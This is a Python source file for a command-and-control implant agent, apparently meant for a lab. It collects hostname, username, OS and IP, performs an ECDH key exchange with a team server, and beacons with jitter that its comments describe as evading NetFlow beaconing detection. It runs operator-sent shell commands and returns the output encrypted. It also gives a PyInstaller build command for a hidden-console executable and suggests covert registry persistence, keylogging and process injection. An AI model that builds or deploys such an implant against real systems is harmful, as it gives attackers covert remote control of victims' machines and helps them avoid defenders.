"""
The implant agent.

Design decisions and the reasoning behind each:

1. UUID as session ID — generated once on first run, persisted to a
   file (or registry on Windows) so the session survives restarts.
   This allows the operator to maintain session continuity.

2. ECDH on first run — the implant generates a fresh keypair every time
   it registers. The private key is discarded after key derivation.
   This provides forward secrecy for the registration exchange.

3. Sleep jitter — instead of sleeping exactly N seconds, the implant
   sleeps N ± (N * jitter_factor) seconds. This disrupts beaconing
   detection which looks for regular intervals in NetFlow data.

4. Task queue — the implant processes one task per check-in cycle.
   Results are submitted before retrieving new tasks. This prevents
   task stacking issues if execution is slow.

5. Error handling — network errors cause exponential backoff rather
   than immediate crash. The implant tries to look dead rather than
   generating noisy error traffic.

COMPILE WITH:
pyinstaller --onefile --noconsole --name agent implant/agent.py
"""

import os
import sys
import uuid
import json
import time
import random
import base64
import platform
import subprocess
import socket
import requests
from pathlib import Path
from crypto import (
    generate_keypair,
    derive_shared_secret,
    encrypt,
    decrypt
)

# ── CONFIGURATION ─────────────────────────────────────────────────────────────
# In a real engagement these would be compiled in or loaded from a config blob
C2_URL          = "http://127.0.0.1:8443"    # Team server URL
SLEEP_SECONDS   = 30                          # Base sleep interval
JITTER_FACTOR   = 0.30                        # ±30% jitter on sleep
MAX_BACKOFF     = 300                         # Maximum backoff on comms failure
SESSION_FILE    = ".session_id"               # Where to persist session ID

# Import the crypto module
# When compiled with PyInstaller, all imports must be available at build time
sys.path.insert(0, str(Path(__file__).parent.parent))

# ── SESSION MANAGEMENT ────────────────────────────────────────────────────────
def get_or_create_session_id() -> str:
    """
    Retrieve an existing session ID or generate a new one.
    
    Persisting the session ID means:
    - Operator maintains session continuity across reboots
    - Implant does not register as a "new" session every restart
    - Task history is preserved for the session
    
    In a real implant this would use a more covert storage location:
    - Windows: Registry key under HKCU\\Software\\Microsoft\\...
    - Linux: Hidden file in ~/.config/ or a steganographic storage
    """
    session_path = Path(SESSION_FILE)
    
    if session_path.exists():
        return session_path.read_text().strip()
    
    new_id = str(uuid.uuid4())
    session_path.write_text(new_id)
    return new_id


# ── TARGET RECONNAISSANCE ─────────────────────────────────────────────────────
def gather_system_info() -> dict:
    """
    Collect basic information about the target system.
    Sent to the server during registration.
    """
    try:
        hostname = socket.gethostname()
    except Exception:
        hostname = "unknown"
    
    try:
        # Get the outbound IP (the IP that routes to the C2)
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip_address = s.getsockname()[0]
        s.close()
    except Exception:
        ip_address = "unknown"
    
    return {
        "hostname":   hostname,
        "username":   os.environ.get("USERNAME") or os.environ.get("USER") or "unknown",
        "os_info":    f"{platform.system()} {platform.release()} {platform.machine()}",
        "ip_address": ip_address,
    }


# ── KEY EXCHANGE AND REGISTRATION ─────────────────────────────────────────────
def register(session_id: str) -> bytes | None:
    """
    Register with the team server and perform ECDH key exchange.
    
    Returns the derived AES-256 key on success, None on failure.
    
    The key exchange happens here:
    1. Generate implant ECDH keypair
    2. Send implant public key to server
    3. Server responds with server public key
    4. Derive shared AES key from: implant_private + server_public
    5. Discard the private key — it is no longer needed
    """
    # Generate a fresh ECDH keypair for this registration
    implant_private_key, implant_public_key_bytes = generate_keypair()
    
    sysinfo = gather_system_info()
    
    payload = {
        "session_id": session_id,
        "public_key": base64.b64encode(implant_public_key_bytes).decode(),
        "hostname":   sysinfo["hostname"],
        "username":   sysinfo["username"],
        "os_info":    sysinfo["os_info"],
        "ip_address": sysinfo["ip_address"],
    }
    
    try:
        resp = requests.post(
            f"{C2_URL}/register",
            json=payload,
            timeout=15,
            verify=False,      # In production use the server's certificate
        )
        resp.raise_for_status()
        data = resp.json()
        
        if data.get("status") == "reconnected":
            # Server already has our key — but we need to re-derive it
            # In production, persist the AES key alongside the session ID
            # For this lab: re-registration will be needed
            return None
        
        # Decode the server's public key
        server_public_key_bytes = base64.b64decode(data["public_key"])
        
        # Derive the shared AES key — this is identical to what the server derived
        aes_key = derive_shared_secret(implant_private_key, server_public_key_bytes)
        
        return aes_key
        
    except Exception as e:
        return None


# ── SLEEP WITH JITTER ─────────────────────────────────────────────────────────
def jittered_sleep(base_seconds: float, jitter: float = JITTER_FACTOR):
    """
    Sleep for base_seconds ± (base_seconds * jitter).
    
    Example with base=30, jitter=0.30:
    Actual sleep is between 21 and 39 seconds.
    
    Why jitter matters for evasion:
    Network defenders use statistical analysis of NetFlow data to detect
    beaconing — regular, periodic connections to the same destination.
    Jitter breaks the periodicity, making the traffic appear more organic.
    
    A 30% jitter is a reasonable balance: enough to disrupt automated
    detection while keeping the check-in interval close to the intended value.
    """
    jitter_seconds = base_seconds * jitter
    actual_sleep = base_seconds + random.uniform(-jitter_seconds, jitter_seconds)
    actual_sleep = max(5, actual_sleep)   # Never sleep less than 5 seconds
    time.sleep(actual_sleep)


# ── TASK EXECUTION ────────────────────────────────────────────────────────────
def execute_task(task: dict) -> str:
    """
    Execute a task and return the output as a string.
    
    Currently supports: shell command execution.
    In a more complete implant this would be extended with:
    - File upload/download
    - Process injection
    - Screenshot capture
    - Keylogging
    - Port scanning
    
    subprocess.run() is used with shell=True intentionally here —
    the operator needs to run arbitrary shell commands.
    Security: the operator controls what is sent, and the implant
    executes on the operator's behalf on a consented target.
    
    timeout=30 prevents a hung command from blocking all future check-ins.
    """
    command = task.get("command", "")
    
    if not command:
        return "Error: empty command"
    
    try:
        result = subprocess.run(
            command,
            shell=True,
            capture_output=True,
            text=True,
            timeout=30,
        )
        output = result.stdout
        if result.stderr:
            output += f"\n[STDERR]\n{result.stderr}"
        return output if output else "(no output)"
        
    except subprocess.TimeoutExpired:
        return "Error: command timed out after 30 seconds"
    except Exception as e:
        return f"Error: {str(e)}"


# ── ENCRYPTED CHECK-IN ────────────────────────────────────────────────────────
def checkin(session_id: str, aes_key: bytes) -> list[dict]:
    """
    Perform an encrypted check-in and retrieve pending tasks.
    
    Returns a list of task dicts on success, empty list on failure.
    
    The check-in payload is encrypted before sending. This means:
    - A network observer sees only ciphertext, not "status: alive"
    - Message integrity is verified by AES-GCM authentication tag
    - Each check-in uses a fresh nonce (no repeat ciphertext)
    """
    checkin_data = json.dumps({"status": "alive"})
    encrypted_payload = encrypt(checkin_data, aes_key)
    
    try:
        resp = requests.post(
            f"{C2_URL}/checkin/{session_id}",
            json={"payload": encrypted_payload},
            timeout=15,
            verify=False,
        )
        resp.raise_for_status()
        
        response_data = resp.json()
        
        # Decrypt the server's response
        decrypted = decrypt(response_data["payload"], aes_key)
        task_data = json.loads(decrypted)
        
        return task_data.get("tasks", [])
        
    except Exception:
        return []


def submit_result(session_id: str, aes_key: bytes, task_id: str, output: str) -> bool:
    """
    Submit task execution results to the server, encrypted.
    """
    result_data = json.dumps({
        "task_id": task_id,
        "output":  output,
    })
    encrypted_payload = encrypt(result_data, aes_key)
    
    try:
        resp = requests.post(
            f"{C2_URL}/result/{session_id}",
            json={"payload": encrypted_payload},
            timeout=15,
            verify=False,
        )
        return resp.status_code == 200
    except Exception:
        return False


# ── MAIN LOOP ─────────────────────────────────────────────────────────────────
def main():
    """
    The main implant loop.
    
    State machine:
    UNREGISTERED → register() → ACTIVE → checkin loop → BACKOFF → ACTIVE
    
    Backoff behaviour:
    On communication failure, the sleep interval doubles (exponential backoff)
    up to MAX_BACKOFF. This prevents noisy retry storms and makes the implant
    look dead rather than struggling during a network outage.
    """
    session_id = get_or_create_session_id()
    aes_key = None
    backoff = SLEEP_SECONDS
    
    # Registration loop — keep trying until we get a key
    while aes_key is None:
        aes_key = register(session_id)
        if aes_key is None:
            time.sleep(backoff)
            backoff = min(backoff * 2, MAX_BACKOFF)
    
    # Reset backoff after successful registration
    backoff = SLEEP_SECONDS
    
    # Main check-in loop
    while True:
        # Retrieve pending tasks
        tasks = checkin(session_id, aes_key)
        
        if tasks is None:
            # Communication failure — apply backoff
            backoff = min(backoff * 2, MAX_BACKOFF)
            time.sleep(backoff)
            continue
        
        # Reset backoff on successful check-in
        backoff = SLEEP_SECONDS
        
        # Execute each task and submit results
        for task in tasks:
            output = execute_task(task)
            submit_result(session_id, aes_key, task["task_id"], output)
        
        # Sleep with jitter before next check-in
        jittered_sleep(SLEEP_SECONDS)


if __name__ == "__main__":
    # Suppress SSL warnings (we're using verify=False in the lab)
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    main()